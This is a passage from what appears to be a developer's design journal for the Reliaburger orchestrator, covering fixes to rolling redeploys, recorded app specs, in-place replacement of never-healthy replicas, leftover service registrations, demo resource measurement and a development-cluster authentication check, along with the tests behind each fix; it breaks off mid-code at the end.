`a_held_app_restarts_the_share_a_power_off_lost` runs the reconciler against a stand-in leader that holds `web` on v1 and an agent with nothing running, from a checkpoint that says the node had converged on v1, and checks that it deploys v1. It never deployed before the fix. `a_held_app_restarts_a_pending_share_with_nothing_running` starts from a pending entry instead, and `a_held_app_leaves_a_pending_share_that_still_runs` checks that one surviving instance still means "don't touch". On the leader's side, `a_node_that_lost_a_held_apps_share_is_handed_the_held_spec` in `src/cluster/placement_index.rs` checks that both nodes of an app whose v2 rollout failed are handed v1, held, including the one whose report shows nothing.

Writing the test turned up one more thing. The first runs passed without the fix about half the time. A rolling redeploy starts ordinal 0's replacement and then retires `existing[0]`, but `existing` came from the supervisor's `HashMap` in no particular order, so the "first" old replica was sometimes `web-1`. The halt then left `web-0` and `web-g1-0` both claiming ordinal 0 and nothing at ordinal 1, which is wrong in its own way, and which happened to make the in-place check refuse. The worker now gets the old instances in ordinal order (`by_ordinal`, a `sort_by_cached_key` on the parsed ordinal), so a roll retires the old replica of the ordinal it has just replaced, and the test is deterministic.

Four tests pin all this. `the_retry_of_a_partly_halted_roll_rolls_the_replica_it_left_behind` builds the halt for real, with a 1700m budget that fits v2's 700m replacement for ordinal 0 but not ordinal 1's after the old 0 retires, then retries v2 with room and checks both replicas run it. `a_partly_halted_roll_whose_share_grows_rolls_every_replica` grows the share to three after the same halt. Both fail every time with the outdated check switched off. `a_partly_halted_roll_whose_refused_replica_moves_retires_it_in_place` shrinks the share to {0} and checks the v2 replica is kept, not rolled. `a_restart_that_finds_a_halts_leftover_keeps_the_version_for_a_held_assignment` checks the restart case in `src/cluster/orchestrate.rs`, and failed before its fix. The review's three follow-ups have a test each: `after_a_restart_a_partly_halted_roll_whose_share_grows_still_rolls` adopts the halted node's records into a new agent and grows the share, `a_fresh_deploy_after_a_retirement_does_not_inherit_outdated_marks` retires the halted app, deploys it fresh and grows the share in place, and `a_rollout_that_stops_before_starting_keeps_the_previous_spec_recorded` spends the generation counter.

That fix left one gap, and a third review closed it (#2619). A restart rebuilt an instance's record from the app's recorded spec of the moment, `deployed_specs`, not from the spec the instance was launched from. The container itself came back right, from its stored OCI spec, but its record didn't. So when ordinal 1 of the halted roll crashed and restarted, its record said v2 while it still ran v1, and after a Bun restart `mark_outdated_adoptions` found nothing to mark. Where v1 and v2 used different images the image check still caught it. A pair that differed only in its environment, resources or command slipped through, and a grown share then kept the v1 replica in place while the node reported v2. The reverse happened too: a v1 replica that restarted during a roll that was then refused and rolled back carried v2 in its record, and a later Bun restart could mark it outdated although it ran the version the node recorded, costing a needless roll.

The cause was that a `WorkloadInstance` held its image and OCI spec, which a restart reuses, but not the `AppSpec` they came from, so anything that needed the spec fetched the app's. Now it carries `launch_spec: Option<AppSpec>`, set wherever an instance is created: a fresh deploy, a rolling replacement, a replica added beside the running ones, and adoption, which reads it back from the record. A restart never changes it, just as it never changes `oci_spec`. `launch_spec_of` answers "which spec does this instance run?", and the record, the restart's egress and network setup all ask it rather than `deployed_specs`. The `Option` is for one case only: a record that names no spec, which falls back to the app's recorded spec, as every record used to. The record's format didn't change, only what a restart writes into its `app_spec` field.

Keeping the spec on the instance also settled two smaller points the same review raised. `note_outdated_instances` marked every instance the stopped roll hadn't started, whatever it ran, so a halted revert roll marked the surviving instances of the version it reverted to. It now marks only an instance whose launch spec is another version than the recorded one (`runs_version`, which `mark_outdated_adoptions` shares). And the stop path dropped an app's marks when the stop began, so a stop that failed partway could leave a mixed-version app running with no marks. `finish_app_stop` now drops them once the stop has finished.

Four tests cover this. `a_restart_of_a_replica_a_halted_roll_left_behind_keeps_its_own_spec` halts a roll from 500m to 700m on the same image, crashes the replica left behind, checks its record still names 500m under its own id, restarts Bun and grows the share, which must roll that replica. It failed on the record check before the fix. `a_replica_restarted_while_its_app_records_a_new_spec_keeps_its_launch_spec` is the rollout-in-progress direction. `a_stopped_rollout_marks_only_instances_of_another_version` and `a_failed_stop_keeps_the_outdated_marks` pin the two smaller points.

Fixing #2619 turned up one more thing that had been wrong all along (#2802). With every record now naming its own instance's spec, which spec does the *app* run after a Bun restart? Adoption answered by setting `deployed_specs` from each record as it went, so the last record it read won. After a halted roll the records name two versions, so the answer depended on the read order. Records come back sorted by instance id, and a rolled replica's id carries its roll's generation, `default__web-g9-1` for v1 and `default__web-g10-0` for v2. Strings sort character by character, and `g10` comes before `g9`. So a node whose v1 arrived in roll 9 came back from a restart saying it ran v1, and marked the v2 replica outdated instead of the v1 one. Status, `relish apps` and the reconciler then disagreed with the spec the cluster wanted until the next deploy put it right.

The app's current spec has to come from somewhere that speaks for the app, not for one instance. There were two candidates. The council holds the desired spec, but adoption runs before the agent loop starts, and a node cut off from the council has to come back knowing what it runs all the same; the placement reconciler sends the desired spec once it can reach the council anyway. So the answer is the node's own: the spec it last recorded for the app. That spec only lived in memory, so Bun now keeps a copy on disk too, one `AppSpecRecord` per app in an `apps` directory beside the instance records. `StoreDeployedSpec`, the one place a deploy, a rollout, a share change or an aborted change records an app's spec, writes it. The write runs in a spawned task, so the agent loop never waits on the disk, and the reply goes back to the deploy worker only once the file is synced. The worker waits for that reply before it starts or retires anything, so no instance record ever names a version the app record hasn't seen. Because each write runs in a task of its own, a deploy cancelled with its write in flight could have that write land after the next deploy's. So every write carries a sequence number, and `AppSpecWrites` skips one older than the newest that has landed. The check and the write happen under a `std::sync::Mutex`, which is fine here for the reason the conventions give: only the blocking task takes it, and never across an `.await`. Adoption reads the app records with the instance records, sets each adopted app's spec from its own, and drops the records of apps that have nothing left on the node. A data directory from an older Bun has no app records. Its apps fall back on their instances' records, but only when every one of them names the same spec, which no read order can change. The instance records' format didn't change, and an older Bun ignores the new directory, so neither `protocol` nor `state` moved.

`a_recorded_spec_written_late_does_not_replace_a_newer_one` runs two prepared writes newest first. `adoption_takes_the_recorded_spec_whatever_order_it_reads_the_records_in` builds the halt for real, with v1 arriving by a roll from v0 so its replicas carry a generation too, at roll generations 1, 8, 9, 10, 98 and 99. Between them those put each version's record last at least once, and the test checks they do. For each, it restarts Bun three times on the same records, and every time the current spec must be v2 and the outdated marks must name exactly the v1 replica. It failed from generation 9 on before the fix.

The integration review found a gap in the order of things. `StoreDeployedSpec` put the new spec in `deployed_specs` first and wrote the record after. When the write failed, the deploy failed as it should, but memory already held the spec no replica ran, so an aborted rollout had lost the spec it restores, and the next deploy reported the wrong one as previous. Memory now waits for the disk. The write's task sends a second op, `CommitDeployedSpec`, back to the loop once the file has landed, and only that op touches `deployed_specs` and answers the worker. A failed write answers the worker with the error straight from the task and changes nothing. The prepared write now returns a `bool`, `false` when a newer write had already landed, because that skipped write mustn't commit its older spec to memory either. `a_spec_record_that_cannot_be_written_leaves_the_running_spec_in_memory` fails a write by putting the records directory under a regular file, then checks that memory still holds v1 and that the next deploy answers v1 as the previous spec.

`an_aborted_rollout_of_a_new_version_stays_a_rollout_failure` keeps the mark for a new version, on a node that ran an older one, one whose last deploy is still pending, and one that ran nothing. `an_aborted_redeploy_of_the_converged_version_for_another_cause_is_still_reported` keeps it for a failed health check and for an abort with no cause. Five tests then run the reconciler itself against a stand-in leader and agent. The node's share grows from one replica to two, and the agent refuses the roll for room. It rolls back, or halts having started nothing, or halts keeping one healthy replacement, each with the reason and events the real worker sends, held or not. In every case the leader receives no failure report, the checkpoint records the version again, and the deploy is retried within the five-second capacity retry rather than the minute an ordinary failure waits in the test. Then the leader gives the node its old share back. After a rollback the node has nothing to do, and after a halt it deploys the old share and so retires whatever the halt left behind. The halted cases failed before each fix.

### Nothing to keep, nothing to roll back to

The 0.3.6 soak found one more redeploy that shouldn't have been a rollout (#2951). An app's first start on a node failed, which is what `soak-secret-thief-ns` is for: it asks for another namespace's secret. The failed replica stayed owned on the node, so the reconciler's retry found an existing instance and called `rolling_redeploy`. A rolling replacement keeps the old replica serving until the new one is healthy, so it needs room for both. On a node with room for exactly one replica, the retry was refused for room the failed replica was holding, and the operator, who had applied the app once, read "rolled back — old instances preserved". In a cluster it was worse: an aborted rollout reports a rollout failure, so the leader marked the app's only version `RolloutFailed`.

Rolling over exists to keep a working version serving, and to bring it back if the new one fails. A replica that never became healthy serves nothing and has nothing to bring back. So when every replica a deploy would replace never became ready, the node replaces them in place: it stops them first, then starts the new ones in the room they leave. Blue-green apps do the same, since there's no blue to keep.

"Never became ready" needs a fact Bun didn't keep. A replica's state says what it is now, `Failed` say, not whether it ever served: a replica that ran for a month and then failed looks the same as one that failed its first probe. So a `WorkloadInstance` now carries `became_ready: bool`, set the first time it reaches `Running` and kept through restarts. An instance adopted after a Bun restart has to earn it again. The first draft counted every adopted instance as ready, since it was running when Bun stopped. That erred the safe way, but it also meant every Bun restart or self-upgrade quietly brought the "room for two" refusal back, for a replica that had never served. Keeping the flag in the adoption record would need a record write every time it flips, so instead an adopted instance with a health check starts with `became_ready = false`, and the first passing probe while it's `Running` sets it. Until that probe, it's either `Running` from adoption or back in its startup, and both are rolled over. So a replica that served before the restart is never stopped first. One with no health check counts as ready at once, as it would have on its first start. The worker asks the agent loop with a new op, `NeverBecameReady`, which answers `true` only if no instance has ever been ready, none is stopping, and none is on its first attempt and still waiting for its first healthy probe (`HealthWait` with no restarts). That last one may yet become ready (a database with a ten-minute start, say), and stopping it for a new version that might fail too would be a bad trade, so it's rolled over as before. A replica that has restarted without ever becoming ready has shown it won't, wherever it is in its next attempt. And one stuck before `HealthWait`, in `Preparing` or `Starting`, is a start that failed partway: the deploy that began it has ended, and nothing will drive it further. That's the soak's case. The first draft of the rule asked for `Failed` or `Stopped` and missed it; the #2950 test caught that. The cluster test caught the restarts: a replica without its workload identity yet isn't given up when its startup runs out, it's restarted, so it never reaches `Failed` at all.

The rest reuses the rolling path. A new enum says what the rollout is replacing:

```rust
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum Replacing {
    Serving,
    NeverReady { same_version: bool },
}
```

`NeverReady { same_version: bool }` is an enum variant that carries data, like a C tagged union whose tag and payload the compiler keeps in step. You can't read `same_version` without first matching on `NeverReady`, so no code can ask a `Serving` rollout whether it retried its own version.

For `NeverReady`, `Replacing::deploy_config` turns the app's `[deploy]` table into stop-first over the whole share: `max_surge = 0`, `max_unavailable` as large as the share, and `auto_rollback = false`, because there is nothing to roll back to. `plan_rolling_step` then retires every old replica before it starts a new one, the same planner and the same retirement code as before. A failed replacement is discarded, and what the node then reports depends on `same_version`. When the deploy retried the version the never-ready replicas ran, which is the #2950 retry of a first deploy, it ends as a failed first deploy does: an error, no `RolloutAborted`, and the leader marks nothing. The first draft did that for every in-place failure, and the review found the hole. Under a cluster-wide rollout, a node whose v1 replicas happened never to come up gets a step to v2, replaces them in place, and v2 fails too. With no `RolloutAborted`, the leader never hears of it: it never marks v2 failed, the step never finishes, and every other node waits behind its surge. So a *new* version that fails in place reports the abort, with `rolled_back: false`, and the leader marks it and stops granting it, as for any failed rollout. Either way the next retry finds nothing left of the app on the node and starts it fresh.

Why an enum and not a `bool` parameter? `rolling_redeploy` already takes nine arguments, and `true` at a call site says nothing; `Replacing::NeverReady` says what it means, and `match` makes every place that cares handle both cases.

The leader's cluster-wide budget ("One budget for the whole cluster", above) needed no change, and that's worth saying because it was a decision. Does a replacement in place spend the unavailable budget? It doesn't add to it: the leader counts a node's replicas that aren't healthy as down already, so a step that only stops replicas that are already down raises nothing, and, like any step that costs nothing extra, it may run past a spent budget, but only alone. The leader still charges the step the app's surge, though the node won't use it, because the leader can't tell a replica that never became healthy from one that failed since. That over-reserves, which is the safe way to be wrong. Often the question doesn't even come up. Until some version of an app has rolled out healthy everywhere, the leader has no released version to hold nodes on. The first draft gated nothing in that case, and every node got the new spec at once. That's right for a first deploy, and for a fix over replicas that never became healthy, because nothing serves. But the review found the case where something does. v1 ran healthy on two nodes and never on a third, so it was never released. Then v2 arrives, and a stop-first app with one replica per node stops both serving replicas together. Gating every unreleased app would make every first deploy a rollout of its own. So `rollout_gate` now also takes the nodes' shares, and gates an unreleased app only while some node reports a healthy share of another version. The nodes that serve hold on the new spec (which means they keep what they run) until they're granted a step within the budget. Because of that, the leader has to read reports for unreleased apps too, and `may_gate` says when: steady state, with a version released and nothing in flight, still reads none.

One race is left on purpose. The worker asks `NeverBecameReady` once, before it stops anything, not again before each stop. A restarted replica could pass its first probe in between and be stopped with the rest. It never served before that moment, so the cost is one just-ready replica for the length of a replacement. Asking per replica would mix stop-first and surge-first in one share.

The agent tests use the #2950 scenario. `a_retried_first_deploy_replaces_its_never_healthy_replica_in_place` gives the node a 500m budget and a 500m app whose first start fails, then retries; it failed with "rolled back — old instances preserved" before the change. `a_new_version_over_never_healthy_replicas_replaces_them_in_place` applies a fixed version instead, `a_failed_replacement_in_place_fails_like_a_first_deploy_not_a_rollout` checks the failure path and the fresh retry after it, `a_replica_that_was_healthy_once_is_still_rolled_over` checks that a replica that served once, failed or not, is still rolled over, and `a_replica_still_on_its_first_startup_is_rolled_over_but_a_restarted_one_is_not` pins the `HealthWait` rule both ways. The review added more. `a_failed_new_version_in_place_reports_the_rollout_failure` checks the abort a new version sends. `a_blue_green_app_replaces_never_healthy_replicas_in_place` covers blue-green. `a_share_with_a_ready_replica_is_rolled_over` checks that one ready replica is enough to roll the whole share. `a_healthy_replica_that_crash_loops_is_still_rolled_over` sends a healthy replica through the real restart path. `an_adopted_replica_earns_ready_again_with_a_probe` restarts Bun under a healthy replica. The #2950 test itself changed: the retry now reuses the failed replica's room, so it grows the app to two replicas to make job work give up the second one's. On the leader's side, in `src/cluster/rollout.rs`, `a_step_over_a_share_that_is_all_down_spends_no_new_unavailability` pins the budget decision. `a_failed_step_over_never_healthy_replicas_stops_the_rollout` checks that the mark stops the rollout. `a_never_released_app_is_gated_while_a_node_serves_another_version`, `a_never_released_app_rolls_its_serving_node_then_the_never_ready_one` and `a_first_deploy_and_a_fix_over_never_healthy_shares_stay_ungated` pin the new gate. `a_released_app_with_a_drifted_healthy_node_stays_ungated` pins its edge. The first version of the gate also fired for a released app in steady state, whenever a node had drifted onto another version, while `may_gate` (rightly) read no reports for it. So the planner and its prefiltered callers disagreed, and the placement index's proptest oracle could catch the difference at random. `a_deploy_over_an_adopted_replica_not_yet_probed_rolls_over_it` pins the restart guarantee: a running replica is never replaced in place, whatever its flag says. The cluster test `a_fix_for_a_first_version_that_never_became_healthy_replaces_it_in_place` runs a first version whose exec check always fails on three real nodes, applies a fixed one whose check takes two seconds to pass, and checks that no node ever lists a new replica beside an old one, and that nothing is marked `RolloutFailed`. It fails with the rule switched off: the node lists `web-0`, restarting, beside `web-g1-0`, starting.

"Either way the next retry finds nothing left of the app on the node and starts it fresh." That sentence turned out to be half true, and the process-runtime lane found the other half ([#3162](https://github.com/reliaburger/reliaburger/issues/3162)). Its `resolve_reflects_scale_up` case scales an app with a port from one replica to three, and on one node the new replica exited as it started. With no process left, the node had no pid to record, so the fresh deploy failed, leaving the replica owned and the app's service registered. The retry replaced the replica in place, the replacement exited too, and it was discarded. So far, as designed. But a discarded replacement takes its backend out of the service, not the service itself. The next retry found no replica, took the fresh path, and asked to register a service that was still there: "service … already registered". That refusal leaves the new replica's reservation behind on purpose, because a registered service is normally one a rollout will publish into. So the retry after it rolled over a reservation the runtime had never created, and asking the process runtime to stop it read an owner directory that didn't exist. "Failed to stop: No such file or directory", again and again, until the case's five minutes ran out.

There were two bugs, and we fixed both. The first is the leftover service. A deploy that ends with nothing of the app on its node now releases the app's service there, as a completed `relish stop` does: `release_empty_service` runs at the end of an aborted rollout and again before every fresh deploy. "Nothing" means no instance in any state, so a replica still waiting on other nodes to confirm its retirement keeps the service, and no backend in the entry. The release is the discovery withdrawal a stop makes (`retire_discovery_service`), then `unregister`. It leaves the ingress route alone, because in a cluster that route also reaches the app's replicas on other nodes. Our first version didn't release anything. Instead the fresh deploy took a leftover registration with the same port and firewall as its own, which was cheaper: no withdrawal for the cluster to confirm, and no re-registration of the same name a moment later. The review found two holes. An operator who changes the port after a failed first deploy still loops on "already registered", only by a different route. And in a cluster, the shortcut skipped what a registration checks: that the council has committed an allocation for the service, and at which VIP. Between them, a withdrawn app could launch again and a re-allocated one could serve under its old address. So the release is now the fix, and the shortcut is only a guard for when the release can't run yet. `reusable_local_service` accepts a leftover only when it's empty, at the asked port and firewall, and, in a cluster, still the council's latest allocation at the same port and VIP. It also has to be a service that isn't on its way out. The release makes two journal writes, either of which can outlast a turn, and if an instance of the app turns up between asks, the release stops there: the journal says `Withdrawn` but the entry is still in the map. A leftover like that is refused, and the next fresh deploy's release finishes the job (`a_fresh_deploy_never_reuses_a_service_whose_release_has_begun`). A replica still waiting for other nodes to confirm its retirement keeps the service, and `releasing_an_empty_service_waits_for_a_deferred_retirement` pins that. `Option::is_some_and` (`false` for `None`, otherwise whatever the closure says) does that last check in one expression.

The second bug is the stop. A stop of an instance the runtime doesn't know now counts as a stop. The process runtime answers `GrillError::NotFound` when the instance has no owner directory at all (`ProcessControl::owner_absent`), as runc does for a container it doesn't know, and `stop_runtime_instance` takes `NotFound` from the stop, the kill or the exit check as "nothing left running". Sidecars already worked that way, through `kill_unless_forgotten`. Only an absent directory counts. A directory that's there with something wrong inside is still an error, because that's the one case where a workload might still be running. The review found one narrow race this opened. A deploy dropped in the middle of `create` can leave its `prepare` queued on the blocking pool. The stop finds no directory, counts the instance stopped, and then the queued `prepare` publishes a `Prepared` generation that nothing will ever start. The next `create` of that id used to refuse it with "previous process generation has not retired", for good. Now `prepare` replaces a `Prepared` generation as it replaces a retired one. It holds the owner lock while it does that, which proves no owner runs the old generation, and a helper still waiting to start it finds a new nonce and refuses.

The tests reproduce the lane's three messages word for word before the fix. `a_retry_after_replacements_that_exited_as_they_started_reuses_the_service` deploys an app with a port to a mock runtime that reports no pid, twice, then lets it start. Before the fix the third deploy failed with "already registered". `a_deploy_that_leaves_no_replica_releases_the_service_for_a_changed_port` checks that the release happened, and that a retry on another port registers that port. `a_fresh_deploy_never_reuses_a_service_with_another_port_or_firewall` and `a_fresh_deploy_never_reuses_a_service_that_still_lists_a_backend` pin the guard. `a_clustered_fresh_deploy_reuses_a_leftover_service_only_under_its_committed_vip` runs the guard against a council allocation three ways: kept, withdrawn and moved to another VIP. `owned_stop_and_kill_of_an_instance_never_created_answer_not_found` asks a real `ProcessGrill` with process owners to stop and kill an instance it never created. `stopping_an_instance_the_process_runtime_never_created_counts_as_stopped` runs the whole stop sequence over one, with and without owners. `owned_create_replaces_a_prepared_generation_nothing_started` creates the same id twice. Why the replica exited as it started on that node, we don't know: the lane keeps Bun's logs, not the workload's.

### Tests

The agent tests drive the real deploy worker against a `MockGrill` with a state override that makes one named replacement fail its health wait: `auto_rollback_after_a_retirement_restores_old_capacity` (three replicas, scenario A above), `auto_rollback_of_a_stop_first_volume_app_restarts_the_old_instance` (scenario B) and `abort_keeps_healthy_new_instances_when_old_capacity_cannot_return`. The share-move tests sit beside them: `a_moved_replica_starts_the_arriving_ordinal_and_retires_the_departing_one` checks that the replica that stays is never stopped, `a_shrunk_share_retires_only_the_departing_replica` and `a_swapped_share_starts_the_new_ordinals_without_a_new_generation` cover the other shapes, and `a_replica_moves_onto_a_full_node_where_a_redeploy_would_not_fit` gives the node a budget its two replicas fill, the soak's situation. All four failed before the change. The unit tests in `src/bun/agent/scale_in_place.rs` pin `share_change` itself for a pure increase, a pure decrease, a swap, one out and one in, an empty share, a reordered share, a version change and a daemon set, and `a_rollout_abort_reason_keeps_the_first_error` in `src/cluster/orchestrate.rs` checks the cause reaches the leader. The planner tests in `src/cluster/rollout.rs` cover one-node-at-a-time release, waiting on an unhealthy share, resuming from reports, ungated first placements and scale changes, and a failed spec that nobody new receives. The state machine tests cover the `RolloutFailed` mark surviving an identical re-apply, clearing on a new spec and on a scale change (`scale_change_clears_rollout_failed`), being set again when the same version fails again, refusing a stale report, refusing a failure of the spec that already rolled out (`a_failure_of_the_released_spec_is_refused`) while still marking a new version's failure after a release, and the ten-target cap. Two tests in the portable suite (`tests/suite/rollout_failed.rs`) apply through the real API against a one-node council: an identical re-apply keeps the mark and prints the warning, and a scale change clears it without one. Three more there post an unauthenticated report the way a plaintext node sends one (#1067): a credential-free cluster marks the spec for a node the app is placed on, refuses a node without the app, and a cluster with a service token refuses it outright. The cluster tests in `tests/placement.rs` (`make test-cluster`) run three real nodes: a one-replica-per-node app keeps two replicas serving through a redeploy, a bad version becomes `RolloutFailed` and stops retrying, a scale change starts a new rollout that fails and is marked again, and `relish rollback` works after every node restarts.

### Watching it on a laptop

Tests prove the rules; they don't let someone evaluating Reliaburger watch a bad version bounce off. `scripts/demo/rollout.sh` does. It applies `examples/phase-1/proc-rollout.toml` as v1, rolls it to v2, runs `relish rollback`, then applies a v3 whose testapp fails every health check, and checks each step against what the app really serves on its port (testapp's `/env/VERSION` route answers with the instance's `VERSION` variable). The last steps are the ones this section is about: v3 marked `RolloutFailed` with v1 still serving, a second identical apply that only warns, and a v2 that clears the mark.

The demo needs a cluster, because `RolloutFailed` is the council's mark, and the first draft started one the quick way: `bun --cluster` with plaintext transports and no `relish init`. Every step passed except the one that mattered. The node rolled v3 back, then logged `the leader refused the rollout failure of default/web: 403 Forbidden` and went back to retrying. The report to `/v1/rollouts/failed` carries the node's service token, and a cluster that never ran `relish init` has none to give it. So `scripts/demo/lib.sh` sets the node up the way the manual does: `relish init` writes the CA and keys, a few `sed` lines point the generated config at a temporary directory and loopback ports, and the first `relish token create` mints the demo's admin token. A demo that takes a shortcut the product doesn't support ends up demonstrating the shortcut.

The shortcut was supported, though. `[security] require_mtls = false` is the documented plaintext opt-in, so the demo had found a real bug, and #1067 fixed it. The issue offered two fixes. The leader could learn about the failure another way, from the state reports every node already sends, but that means a new field in `StateReport`, a wire change, a protocol bump, and the leader turning a report into a Raft write it otherwise makes only from an API call. Or the node could report the way it already talks to the leader about everything else. How does a plaintext node fetch its placements with no token, then? The placements handler, which every node polls every couple of seconds, lets it in without credentials on exactly this kind of cluster. So the rollout-failure handler now asks the same question, with the check pulled out of the placements handler so the two can't drift apart:

```rust
pub(super) async fn credential_free_development_cluster(
    auth: Option<&crate::sesame::auth::AuthContext>,
    state: &ApiState,
) -> bool {
    auth.is_none()
        && state.service_token.is_none()
        && state.cluster_http.scheme() == "http"
        && match &state.token_store {
            Some(tokens) => tokens.read().await.is_empty(),
            None => true,
        }
}
```

No authenticated caller, no service token, plain HTTP, and an empty token store. That's the bootstrap window from Chapter 10 on a cluster that has no master key, and in that window the API already lets an anonymous caller apply, delete and roll back any app. Taking a failure report there gives nobody anything new. We still narrowed it: without credentials the leader takes a report only when the node it names has a placement of the app, so the report can say "my rollout failed" and nothing wider. A node with the wrong idea of who it is gets a 403 and backs off, as before. The moment the cluster has a master key or its first token, the handler is back to `require_system`. The fix touches no wire format or stored state, so `CURRENT` stays where it was.

That left a trap, which the same agent found (#1248). The window closes for the nodes too: the moment someone creates the first API token, the store isn't empty, and every placement poll and failure report from a node with no master key gets 401. Nothing on the cluster says why, it just stops converging. The issue offered two fixes: give the nodes an identity before the window closes, or refuse to close it. An identity for the nodes is the master key, which already exists and already does this job, so inventing a second one made no sense. `token_create_handler` now asks the same `credential_free_development_cluster` question, with no caller, before it writes anything, and answers 409 Conflict with a message that names `[security] master_key_path`. It's the right status: the request is fine, the cluster's state is what makes it unsafe. A test builds a council with an empty token store and no service token, asks for the first token, and checks the 409, the message, and that no token reached Raft. The existing create test now gives its router a service token, since it's a cluster with a master key that we want to see succeed. Before 0.3.3's outside testers, a docs truth pass noticed the manual quoted that message and `relish` printed something else: `API error (status 409): {"error":"refusing…"}`, JSON and all, because `issue_token` put the whole body in `RelishError::ApiError`. It now takes the body's `error` field when there is one (`api_sentence`, the same thing `relish lease` already did for its refusals), so people read `API error (status 409): refusing to create the first API token: …`. The status stays in the variant, so an agent's error code is the same as before.

`scripts/demo/lib.sh` grew a `DEMO_PLAINTEXT=1` mode so the bug can't come back unnoticed: it runs `relish init --development-plaintext`, drops the master key and identity from the config, and drives the node over plain HTTP with no token. `tests/demos.rs` runs the rollout demo both ways under `make test-cluster`, and the demo now also checks that once v3 is marked the node logs no more failed deploys, which is what "stops retrying" looks like from the outside. Before the fix, the plaintext run logged the 403 and a fresh attempt every 5, 10, 20 and 40 seconds until the demo gave up waiting for the mark.

That check once failed on CI when nothing was retrying. The node logs its failed attempt only after the leader answers the report, and the leader answers only after it has committed the mark and its audit record has reached disk. On a slow CI disk, `relish status` showed `RolloutFailed` while the line for that first attempt was still on its way, so the demo counted zero failures, then one, and called the late line a retry. The line said `attempt 1`, and a real retry would say `attempt 2`. The demo now waits for that first failure to reach the log before it starts counting. A check that watches a log has to start counting after the event it is judging has been logged, not when some other part of the system first reports it.

`examples/phase-1/container-rollout.toml` is the container version, with `strategy = "blue-green"` on podinfo. The process version can't roll surge-first: two testapp instances can't both listen on one host port, so it sets `max_surge = 0` and `max_unavailable = 1` and the planner retires before it starts.

### What the demo costs

Reliaburger says it's light. A demo that rolls three versions and never shows what that cost the laptop asks the audience to take the claim on trust, so the demos measure themselves (#671). `scripts/demo/resources.py` runs in the background from the moment `demo_start` launches Bun to the moment `demo_stop` shuts it down, which is why it lives in `lib.sh`: the rollout and GitOps demos gained it without a line changing in either. Before each heading, `demo_step` prints the latest sample on one line, and the demo ends with a table:

```text
    resources: bun 109.5 MiB, 66.7 % CPU · 2 workloads 23.8 MiB, 1.0 % CPU

==> Roll back: the council remembers the last version that rolled out healthy
...
==> Resource use: 25 samples over 24 s on demo-node
                     average           peak
  bun CPU               70.4 %         94.6 %
  bun memory           109.7 MiB      117.3 MiB
  workload CPU           0.3 %          1.0 %
  workload memory       17.2 MiB       24.3 MiB
  CPU is a percentage of one core.
  network: not measured (a local node talks over loopback, which neither Linux nor macOS counts per process)
```

That's a debug build on a laptop running a dozen other builds, and the first run's numbers were the first surprise: Bun at two thirds of a core to roll one app. A debug build of anything Tokio-heavy is slow, which is why the manual tells you to point `BUN` at a release build before quoting a number. The measurement is the point. Before it, nobody could have told you what the demo cost at all.

The issue's first wish was a graph that moves with the asciinema recording. That turns out to be the hard version. The tour's recording trims idle time to two seconds and plays setup four times faster, so a chart drawn against the wall clock drifts away from the terminal it's meant to sit beside, and keeping the two in step would mean a custom player. The readout line gets the same effect for free: it's part of the terminal output, so it lands in the recording at exactly the moment it describes, whatever the player cuts. For a chart, `DEMO_RESOURCES_OUT=dir` keeps the samples as `resources.csv` and draws `cpu.svg` and `memory.svg` with the soak charts' code from `scripts/release/soak_charts.py`, the demo's steps marked along the time axis where the soak marks its faults. Reusing it took three small changes there: time steps of seconds for a run that lasts a minute, a `key` argument so the legend says "demo step" instead of "upgrade walk", and a `step` mark that draws as a tick.

Two details decide whether the numbers are honest. The first is what counts as a workload. The obvious answer, Bun's descendants, misses most of them: the process runtime runs each workload under an owner process that outlives Bun on purpose (so a Bun restart doesn't kill your app), and an owner that outlives its parent gets re-parented to `init` or `launchd`. The sampler finds them by their command lines, which name the node's data directory, and adds their descendants. The second is what isn't measured. A one-node demo talks to itself over loopback, and neither Linux nor macOS keeps per-process byte counts for that without eBPF or `nettop` parsing. Rather than print a system-wide loopback figure that includes the browser in the next window, the summary says network wasn't measured. The tour is different: its nodes are Lima VMs, so `scripts/demo/tour.sh` samples each guest through `limactl shell` every five seconds and reports Bun, the whole guest (Bun, its workloads and the operating system together) and the guest's network links. A VM's traffic is its own, so there it's worth counting.

The sampler is a Python script, like the soak's tooling, not a `relish` subcommand. It reads `/proc` on Linux and `ps` on macOS, and whatever it can't read it leaves blank instead of failing the demo: a demo that dies because `ps` printed a column differently would be measuring the wrong thing. `scripts/ci/test_demo_resources.py` covers the parsing (macOS's `1:02.50` and Linux's `00:01:02` for the same minute of CPU, a `/proc/PID/stat` whose command name has spaces and parentheses in it), the CPU arithmetic, a restarted Bun whose tick count went backwards, the CSV and the summary. `tests/demos.rs` checks every live run prints both the readout and the summary, so a sampler that silently stops sampling fails `make test-cluster`.

### What we learned

The bug in the abort wasn't in a tricky line. Each step was locally reasonable: tear down what you started, keep what you didn't touch. The mistake was not writing down the invariant the whole function had to keep, "never end below the capacity you started with", and testing for it. Once it was written down, the fix was mostly reuse.


## Serving isn't the same as reported

The burger demo found this one (#1353). Its `cheese` app ran one replica, and the tour rolled it from v1 to v2 with the default `max_surge = 1` and `max_unavailable = 0`. That's the setting whose whole promise is "never fewer than you asked for". The rollout finished in ten seconds, and for three to six of them no node had a healthy `cheese` backend. The counters that call `cheese` by name got `EPERM` from `connect()`, which is the connect hook saying "this service has nothing healthy to give you" (Chapter 3's `onion_connect`), not a timeout. With two replicas it never happened, so the demo shipped with two and an issue.

The local half of the rollout was right. `start_replacement` waits for the new instance's health check, publishes its backend into the node's service map, and only then lets the planner retire anything. On the node running both instances, traffic moved across without a gap. The other nodes don't read that service map, though. They read the leader's endpoint catalogue, and the leader builds it from node reports, in `build_endpoint_catalog`:

```rust
let healthy = matches!(app.health_status, ReportHealthStatus::Healthy);
```

and a node's report says `Healthy` only for an instance whose supervisor state is `Running`. A rolling replacement doesn't get there until `finalise_rolling_deploy`, which runs after every old instance has drained and stopped, and after the leader has answered the old one's address release. Meanwhile the old instance went to `Stopping` the moment its retirement began. So for every report in between, the node said "new one starting, old one stopping", the catalogue marked both backends unhealthy, and every other node's connect hook refused the service. Two replicas hid it because the second old instance kept serving while the first was swapped.

Why was the replacement still `Starting`? Because the supervisor's lifecycle only takes it over at finalisation: health checks, crash restarts, the lot. That's deliberate. A rollout that aborts must be able to tear its replacements down without a restart driver racing it, so we didn't want to hand the replacement to supervision early just to change one word in a report. The report is what was wrong. It should describe what the node routes to, and the node routes to the replacement from the moment its backend is published. `handle_snapshot_request` now asks for each instance's *reported* state:

```rust
fn reported_state(&self, instance: &WorkloadInstance) -> ContainerState {
    if !matches!(
